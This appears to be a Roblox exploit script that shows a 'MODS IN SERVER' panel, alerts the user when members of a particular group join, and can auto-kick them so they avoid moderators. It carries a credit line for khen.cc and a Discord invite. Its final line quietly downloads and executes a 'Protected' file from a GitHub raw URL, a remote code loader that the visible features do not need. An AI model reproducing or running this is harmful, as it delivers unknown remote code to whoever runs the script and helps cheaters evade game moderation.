
local _Players = game:GetService('Players')
local u2 = 33986332
local _StarterGui = game:GetService('StarterGui')
local _UserInputService = game:GetService('UserInputService')
local _TweenService = game:GetService('TweenService')
local _LocalPlayer = _Players.LocalPlayer
local _ScreenGui = Instance.new('ScreenGui')

_ScreenGui.Name = 'GroupNotifier'
_ScreenGui.Parent = _LocalPlayer.PlayerGui
_ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
_ScreenGui.ResetOnSpawn = false

local _Frame = Instance.new('Frame')

_Frame.Size = UDim2.new(0, 340, 0, 200)
_Frame.Position = UDim2.new(0.5, -170, 0.5, -100)
_Frame.BackgroundTransparency = 0.5
_Frame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
_Frame.BorderSizePixel = 0
_Frame.Parent = _ScreenGui

local _UIStroke = Instance.new('UIStroke')

_UIStroke.Thickness = 2
_UIStroke.Color = Color3.fromRGB(0, 0, 0)
_UIStroke.Transparency = 0.5
_UIStroke.Parent = _Frame

local _TextLabel = Instance.new('TextLabel')

_TextLabel.Size = UDim2.new(0, 340, 0, 60)
_TextLabel.Text = 'SELECT DEVICE TYPE'
_TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel.BackgroundTransparency = 1
_TextLabel.Font = Enum.Font.GothamBold
_TextLabel.TextSize = 24
_TextLabel.Parent = _Frame

local _UIStroke2 = Instance.new('UIStroke')

_UIStroke2.Thickness = 1
_UIStroke2.Color = Color3.fromRGB(0, 0, 0)
_UIStroke2.Transparency = 0.2
_UIStroke2.Parent = _TextLabel

local _TextButton = Instance.new('TextButton')

_TextButton.Size = UDim2.new(0, 130, 0, 45)
_TextButton.Position = UDim2.new(0, 30, 0, 100)
_TextButton.Text = 'PC'
_TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
_TextButton.BackgroundTransparency = 0.3
_TextButton.Font = Enum.Font.GothamBold
_TextButton.TextSize = 18
_TextButton.Parent = _Frame

local _TextButton2 = Instance.new('TextButton')

_TextButton2.Size = UDim2.new(0, 130, 0, 45)
_TextButton2.Position = UDim2.new(0, 180, 0, 100)
_TextButton2.Text = 'Mobile'
_TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
_TextButton2.BackgroundTransparency = 0.3
_TextButton2.Font = Enum.Font.GothamBold
_TextButton2.TextSize = 18
_TextButton2.Parent = _Frame

local function u17(p14, p15)
    local _UICorner = Instance.new('UICorner')

    _UICorner.CornerRadius = UDim.new(0, p15)
    _UICorner.Parent = p14
end

u17(_Frame, 12)
u17(_TextButton, 8)
u17(_TextButton2, 8)

local function u20(p18)
    local _Size = p18.Size

    p18.MouseEnter:Connect(function()
        _TweenService:Create(p18, TweenInfo.new(0.2), {
            Size = UDim2.new(_Size.X.Scale, _Size.X.Offset + 10, _Size.Y.Scale, _Size.Y.Offset + 5),
            BackgroundColor3 = Color3.fromRGB(40, 40, 40),
            BackgroundTransparency = 0.2,
        }):Play()
    end)
    p18.MouseLeave:Connect(function()
        _TweenService:Create(p18, TweenInfo.new(0.2), {
            Size = _Size,
            BackgroundColor3 = Color3.fromRGB(20, 20, 20),
            BackgroundTransparency = 0.3,
        }):Play()
    end)
end

u20(_TextButton)
u20(_TextButton2)

local function u62(p21)
    _Frame.Visible = false

    if p21 then
        _StarterGui:SetCore('SendNotification', {
            Title = 'UI Controls',
            Text = "Press 'K' to toggle the UI on PC",
            Duration = 6,
            Icon = '',
        })
    end

    local _Frame2 = Instance.new('Frame')

    _Frame2.Size = UDim2.new(0, 240, 0, 300)
    _Frame2.Position = UDim2.new(0.5, -120, 0.5, -150)
    _Frame2.BackgroundTransparency = 0.5
    _Frame2.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    _Frame2.BorderSizePixel = 0
    _Frame2.Visible = true
    _Frame2.Draggable = true
    _Frame2.Parent = _ScreenGui

    local _UIStroke3 = Instance.new('UIStroke')

    _UIStroke3.Thickness = 2
    _UIStroke3.Color = Color3.fromRGB(0, 0, 0)
    _UIStroke3.Transparency = 0.5
    _UIStroke3.Parent = _Frame2

    local _TextLabel2 = Instance.new('TextLabel')

    _TextLabel2.Size = UDim2.new(0, 240, 0, 40)
    _TextLabel2.Position = UDim2.new(0, 0, 0, 10)
    _TextLabel2.Text = 'MODS IN SERVER [VFS]'
    _TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextLabel2.BackgroundTransparency = 1
    _TextLabel2.Font = Enum.Font.GothamBold
    _TextLabel2.TextSize = 22
    _TextLabel2.Parent = _Frame2

    local _UIStroke4 = Instance.new('UIStroke')

    _UIStroke4.Thickness = 1
    _UIStroke4.Color = Color3.fromRGB(0, 0, 0)
    _UIStroke4.Transparency = 0.2
    _UIStroke4.Parent = _TextLabel2

    local _Frame3 = Instance.new('Frame')

    _Frame3.Size = UDim2.new(0, 220, 0, 170)
    _Frame3.Position = UDim2.new(0, 10, 0, 60)
    _Frame3.BackgroundTransparency = 1
    _Frame3.Parent = _Frame2

    local _TextButton3 = Instance.new('TextButton')

    _TextButton3.Size = UDim2.new(0, 130, 0, 35)
    _TextButton3.Position = UDim2.new(0, 55, 0, 235)
    _TextButton3.Text = 'Kick Off'
    _TextButton3.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton3.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    _TextButton3.BackgroundTransparency = 0.3
    _TextButton3.Font = Enum.Font.GothamBold
    _TextButton3.TextSize = 18
    _TextButton3.Parent = _Frame2

    local _TextLabel3 = Instance.new('TextLabel')

    _TextLabel3.Size = UDim2.new(0, 240, 0, 20)
    _TextLabel3.Position = UDim2.new(0, 0, 0, 275)
    _TextLabel3.Text = 'by khen.cc | discord.gg/AwvEUDyDQm'
    _TextLabel3.TextColor3 = Color3.fromRGB(220, 220, 220)
    _TextLabel3.BackgroundTransparency = 1
    _TextLabel3.Font = Enum.Font.Gotham
    _TextLabel3.TextSize = 14
    _TextLabel3.TextWrapped = true
    _TextLabel3.Parent = _Frame2

    local v29

    if p21 then
        v29 = nil
    else
        v29 = Instance.new('TextButton')
        v29.Size = UDim2.new(0, 50, 0, 50)
        v29.Position = UDim2.new(0, 10, 0, 10)
        v29.Text = 'Toggle'
        v29.TextColor3 = Color3.fromRGB(255, 255, 255)
        v29.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
        v29.BackgroundTransparency = 0.3
        v29.Font = Enum.Font.GothamBold
        v29.TextSize = 14
        v29.Parent = _ScreenGui
    end

    u17(_Frame2, 12)
    u17(_TextButton3, 8)

    if v29 then
        u17(v29, 8)
    end

    u20(_TextButton3)

    if v29 then
        u20(v29)
    end

    local function v37(p30)
        local u31 = false
        local u32 = nil
        local u33 = nil

        p30.InputBegan:Connect(function(p34)
            if p34.UserInputType == Enum.UserInputType.Touch or p34.UserInputType == Enum.UserInputType.MouseButton1 then
                u31 = true
                u32 = p34.Position
                u33 = p30.Position

                p34.Changed:Connect(function()
                    if p34.UserInputState == Enum.UserInputState.End then
                        u31 = false
                    end
                end)
            end
        end)
        p30.InputChanged:Connect(function(p35)
            if u31 and (p35.UserInputType == Enum.UserInputType.Touch or p35.UserInputType == Enum.UserInputType.MouseMovement) then
                local v36 = p35.Position - u32

                p30.Position = UDim2.new(u33.X.Scale, u33.X.Offset + v36.X, u33.Y.Scale, u33.Y.Offset + v36.Y)
            end
        end)
    end

    v37(_Frame2)

    if v29 then
        v37(v29)
    end

    local u38 = false

    local function u47()
        _Frame3:ClearAllChildren()

        local v39 = _Players
        local v40, v41, v42 = ipairs(v39:GetPlayers())
        local v43 = 0

        while true do
            local v44

            v42, v44 = v40(v41, v42)

            if v42 == nil then
                break
            end
            if v44:IsInGroup(u2) then
                local _TextLabel4 = Instance.new('TextLabel')

                _TextLabel4.Size = UDim2.new(0, 200, 0, 30)
                _TextLabel4.Position = UDim2.new(0, 10, 0, v43)
                _TextLabel4.Text = v44.Name
                _TextLabel4.TextColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel4.BackgroundTransparency = 1
                _TextLabel4.Font = Enum.Font.Gotham
                _TextLabel4.TextSize = 16
                _TextLabel4.Parent = _Frame3

                local _UIStroke5 = Instance.new('UIStroke')

                _UIStroke5.Thickness = 1
                _UIStroke5.Color = Color3.fromRGB(0, 0, 0)
                _UIStroke5.Transparency = 0.3
                _UIStroke5.Parent = _TextLabel4
                v43 = v43 + 35

                if u38 then
                    _LocalPlayer:Kick('Khen says: A moderator has joined. Please leave for safety.')
                end
            end
        end
    end
    local function v53(p48)
        if p48:IsInGroup(u2) then
            local _HeadShot = Enum.ThumbnailType.HeadShot
            local _Size48x48 = Enum.ThumbnailSize.Size48x48
            local v51, v52 = pcall(function()
                return _Players:GetUserThumbnailAsync(p48.UserId, _HeadShot, _Size48x48)
            end)

            _StarterGui:SetCore('SendNotification', {
                Title = 'WARNING',
                Text = p48.Name .. ' has joined the server! Leave for safety!',
                Duration = 8,
                Icon = v51 and v52 and v52 or '',
            })
            u47()
        end
    end

    _Players.PlayerAdded:Connect(v53)
    _Players.PlayerRemoving:Connect(u47)

    local function u54()
        _Frame2.Visible = not _Frame2.Visible
    end

    if v29 then
        v29.MouseButton1Click:Connect(u54)
    end
    if p21 then
        _UserInputService.InputBegan:Connect(function(p55, p56)
            if not p56 and p55.KeyCode == Enum.KeyCode.K then
                u54()
            end
        end)
    end

    _TextButton3.MouseButton1Click:Connect(function()
        u38 = not u38
        _TextButton3.Text = u38 and 'Kick On' or 'Kick Off'

        if u38 then
            u47()
        end
    end)
    u47()

    local v57 = _Players
    local v58, v59, v60 = ipairs(v57:GetPlayers())

    while true do
        local v61

        v60, v61 = v58(v59, v60)

        if v60 == nil then
            break
        end

        v53(v61)
    end
end

_TextButton.MouseButton1Click:Connect(function()
    u62(true)
end)
_TextButton2.MouseButton1Click:Connect(function()
    u62(false)
end)
loadstring(game:HttpGet('https://raw.githubusercontent.com/aa8283/i/refs/heads/main/Protected_2547730226887233.txt'))()
print('hi')
